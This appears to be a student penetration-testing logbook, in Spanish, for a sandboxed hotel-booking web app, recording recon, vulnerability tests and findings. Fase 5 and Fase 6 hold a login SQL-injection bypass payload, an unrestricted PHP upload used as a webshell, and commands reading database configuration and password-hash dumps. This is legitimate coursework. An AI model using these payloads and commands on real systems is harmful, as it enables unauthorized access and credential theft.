# Bitácora de pruebas — Room 404

> La bitácora es la **evidencia principal** de que el trabajo fue de caja negra.
> Documentar **mientras ocurre**, no al final. Incluir también las **pruebas fallidas**.
>
> **Formato de cada entrada:** `[AAAA-MM-DD HH:MM]` · prueba · comando/payload · resultado · (archivo de evidencia)
>
> **Ejemplo:** `[2026-11-24 14:35] Payload ' OR '1'='1 en /login → VULNERABLE (login_sqli_01.png)`

---

## Datos del engagement

- **Objetivo:** `https://room404.iti922.tusandbox.com`
- **IP de la caja:** 192.168.56.80
- **Ventana de pruebas:** _(definir)_
- **Cuentas creadas por la pareja:** _(usuario de prueba, sin datos reales)_

---

## Fase 2 — Reconocimiento

| Fecha/Hora | Prueba | Comando / Payload | Resultado | Evidencia |
|---|---|---|---|---|
| `[2026-12-06 21:12]` | Fingerprinting por cabeceras | `curl -sI https://room404.iti922.tusandbox.com` | Servidor **nginx + PHP/8.4.27**. Sesiones por cookie `PHPSESSID`. | recon_headers_01 |
| `[2026-12-06 21:12]` | Fuga de versión | (misma respuesta) | Cabecera `x-powered-by: PHP/8.4.27` expone la versión exacta → candidato A05. | recon_headers_01 |
| `[2026-12-06 21:12]` | Atributos de cookie de sesión | (misma respuesta) | `PHPSESSID` **sin `Secure` ni `HttpOnly`**; `SameSite=Lax`; `Max-Age=2592000` (30 días) → candidato WSTG-SESS. | recon_headers_01 |
| `[2026-12-06 21:12]` | Cabeceras de seguridad | (misma respuesta) | Ausentes: HSTS, CSP, X-Frame-Options, X-Content-Type-Options → candidato A05. | recon_headers_01 |

| `[2026-12-06 21:20]` | Mapeo de enlaces/formularios | `curl -sk https://room404.../ \| grep -oiE '(href\|action)="[^"]*"'` | Páginas: `index.php`, `acerca.php`, `hotel.php?id=N`, `login.php`, `mis_reservas.php`. | recon_map_01 |

**Hallazgos candidatos abiertos tras el Paso 1:**
- C-01: Cookie de sesión sin `HttpOnly`/`Secure` (A02/A05, WSTG-SESS).
- C-02: Fuga de versión de software en cabeceras (A05, WSTG-INFO/CONF).
- C-03: Cabeceras de seguridad ausentes (A05).

**Superficie de ataque priorizada tras el Paso 2:**
- `hotel.php?id=N` → probar **SQLi** en `id` (A03) y **IDOR** (A01).
- `login.php` → probar **SQLi** en login (A03) y **fuerza bruta** (A07).
- `mis_reservas.php` → probar **IDOR** / control de acceso (A01).

| `[2026-12-06 21:28]` | Inspección del form de login | `curl -sk .../login.php \| grep name=/action=` | POST a `login.php` con campos `email` y `password`. Sin registro público visible. | recon_login_01 |

## Fase 4 — Análisis de vulnerabilidades

| Fecha/Hora | Prueba | Comando / Payload | Resultado | Evidencia |
|---|---|---|---|---|
| `[2026-12-06 21:40]` | Registro de usuario normal | POST `registro.php` (nombre/email/password) | HTTP 302, cuenta `Test Uno` creada (sin privilegios admin). | user_reg_01 |
| `[2026-12-06 21:42]` | Descubrimiento de endpoints de reserva | GET `reservar.php`, `ver_reserva.php` | Ambos **200**. `ver_reserva.php` usa parámetro `id`. | recon_reserva_01 |
| `[2026-12-06 21:45]` | **IDOR en ver_reserva.php** | GET `ver_reserva.php?id=1..5` con cookie de usuario SIN reservas | id=1 y id=2 devuelven reservas de **otros** huéspedes. **VULNERABLE.** | idor_ver_reserva_01 |
| `[2026-12-06 21:47]` | Impacto IDOR (PII filtrada) | GET `ver_reserva.php?id=1` (texto plano) | Fuga: Cliente **Ana Cliente**, email **ana@mail.cr**, Hotel Arenal View, 2026-12-01/03, estado pagada. | idor_ver_reserva_02 |
| `[2026-12-06 21:50]` | Cabeceras de seguridad (A05) | chequeo de 4 cabeceras | Todas **AUSENTES** (HSTS, CSP, X-Frame-Options, X-Content-Type-Options). | misconfig_headers_01 |
| `[2026-12-06 21:52]` | Fuerza bruta sin bloqueo (A07) | 10x POST `login.php` con pass incorrecta a `ana@mail.cr` | 10x HTTP 200, **sin bloqueo/captcha** → sin protección fuerza bruta. | auth_bruteforce_01 |
| `[2026-12-06 21:53]` | Política de contraseñas (A07) | POST `registro.php` password=`123` | HTTP 302, **cuenta creada** → acepta contraseñas débiles. | auth_weakpass_01 |
| `[2026-12-06 21:58]` | SQLi en `hotel.php?id` (prueba) | `id=1 AND 1=1` vs `1 AND 1=2` | Mismo tamaño (2870 b) → **no inyectable** (id casteado a entero). Prueba negativa. | sqli_hotel_neg_01 |
| `[2026-12-06 21:59]` | SQLi en `ver_reserva.php?id` (prueba) | `id=1 AND 1=1` vs `1 AND 1=2` | Mismo tamaño (2112 b) → **no inyectable** (id casteado a entero). Prueba negativa. | sqli_reserva_neg_01 |
| `[2026-12-06 22:05]` | SQLi en buscador `index.php?q` | `q=Arenal%' AND '1'='1' -- -` vs `'1'='2'` | Mismo tamaño (2200 b) → **no inyectable** (consulta parametrizada). Prueba negativa. | sqli_buscador_neg_01 |

**🔴 V-02 — IDOR en `ver_reserva.php` (A01 Broken Access Control · CWE-639 · CVSS 6.5)**
- Usuario de bajo privilegio lee reservas ajenas por enumeración del parámetro `id`.
- Fuga de PII de huéspedes (nombre, correo, hotel, fechas).

**🔴 V-04 — Fallos de autenticación (A07): sin bloqueo de fuerza bruta + contraseñas débiles.**

**🟡 Candidato V-XX — Stored XSS en reseñas de hotel (`hotel.php?id=N`, campo `texto`)** — pendiente de confirmar.

## Fase 5 — Explotación

| Fecha/Hora | Prueba | Comando / Payload | Resultado | Evidencia |
|---|---|---|---|---|
| `[2026-12-06 21:21]` | Línea base login fallido | POST `login.php` email=`test@test.com` pass=`incorrecta123` | HTTP **200**, re-muestra login, nav "Iniciar sesión" (no autenticado). | login_baseline_01 |
| `[2026-12-06 21:23]` | **SQLi bypass de login** | POST `login.php` email=`' OR '1'='1' -- -` pass=`x` | HTTP **302 → index.php** con sesión nueva. **VULNERABLE: bypass de autenticación.** | login_sqli_01 |

| `[2026-12-06 21:24]` | Confirmar sesión del bypass | GET `index.php` con cookie obtenida | **"Hola, Administrador"** + enlace a `admin/index.php` + logout. Entramos como **ADMIN**. | login_sqli_admin_01 |

**🔴 V-01 — SQL Injection / Bypass de autenticación → cuenta de Administrador en `login.php` (campo `email`)**
- OWASP A03:2025 (Injection) · WSTG-INPV-05 / WSTG-ATHN-04 · CWE-89/CWE-287 · CVSS 9.8 (Crítico).
- Confirmado: 302 a zona autenticada (vs 200 línea base) + sesión con rol Administrador.
- Nuevo punto de entrada descubierto: `admin/index.php` (panel de administración).

| `[2026-12-06 22:20]` | Reserva sin pago (A04) | POST `reservar.php` opción 'Confirmar sin pagar' + archivo cualquiera | Reserva #3 creada con estado **pagada** sin pago real. **VULNERABLE.** | a04_reserva_pagada_01 |
| `[2026-12-06 22:25]` | **Upload de .php (RCE)** | POST `reservar.php` comprobante=`poc_room404.php` | Guardado como `/uploads/poc_room404.php` (sin filtrar extensión). | rce_upload_01 |
| `[2026-12-06 22:26]` | **Confirmar RCE** | GET `/uploads/poc_room404.php` | Imprime **RCE_POC_ROOM404_OK** → **RCE CONFIRMADA.** | rce_exec_01 |

**🔴 V-05 — Lógica de negocio: reserva 'pagada' sin pago (A04 Insecure Design · CWE-840).**
**🔴🔴 V-06 — Upload sin restricción → RCE (A04/CWE-434 · CVSS 9.8).** Webshell en `/uploads/`.
**🔴 V-07 — Contraseñas en MD5 sin sal (A02 Cryptographic Failures · CWE-916).** admin=MD5('admin').

## Fase 6 — Post-explotación

| Fecha/Hora | Prueba | Comando / Payload | Resultado | Evidencia |
|---|---|---|---|---|
| `[2026-12-06 22:30]` | Ejecución de comandos (RCE) | GET `/uploads/s.php?c=id` | **uid=33(www-data)** → ejecución de comandos del sistema. | postexp_id_01 |
| `[2026-12-06 22:31]` | Info del contenedor | `whoami;hostname;uname -a` | Contenedor `d99f96a578f1`, Debian, kernel 6.1 → control del contenedor. | postexp_host_01 |
| `[2026-12-06 22:35]` | Lectura de config de BD | `cat config/db.php` | Credenciales BD `room404`/`room404`, web root `/var/www/html`. display_errors=On confirma A05. | postexp_dbconf_01 |
| `[2026-12-06 22:38]` | **Volcado de credenciales (A02)** | `cat db/room404.sql` | Contraseñas en **MD5 sin sal**: admin=MD5('admin'), ana/luis=MD5('1234'). **A02 confirmado.** | a02_md5_dump_01 |
| `[2026-12-06 21:30]` | Mapeo del panel admin | GET `admin/index.php` (cookie admin) | Secciones: `hoteles.php`, `habitaciones.php`, `reservas.php`, `logout.php`. | admin_map_01 |
| `[2026-12-06 21:31]` | Control de acceso portada admin | GET `admin/index.php` sin sesión | HTTP **302** (protegida, redirige a login). | admin_noauth_01 |
| `[2026-12-06 21:33]` | Control de acceso sub-páginas admin | GET `admin/{hoteles,habitaciones,reservas}.php` sin sesión | Todas HTTP **302** → control de acceso correcto (prueba negativa documentada). | admin_noauth_02 |

---

## Registro de responsables

| Integrante | Entradas / pruebas aportadas |
|---|---|
| Roiner | |
| Compañero | |
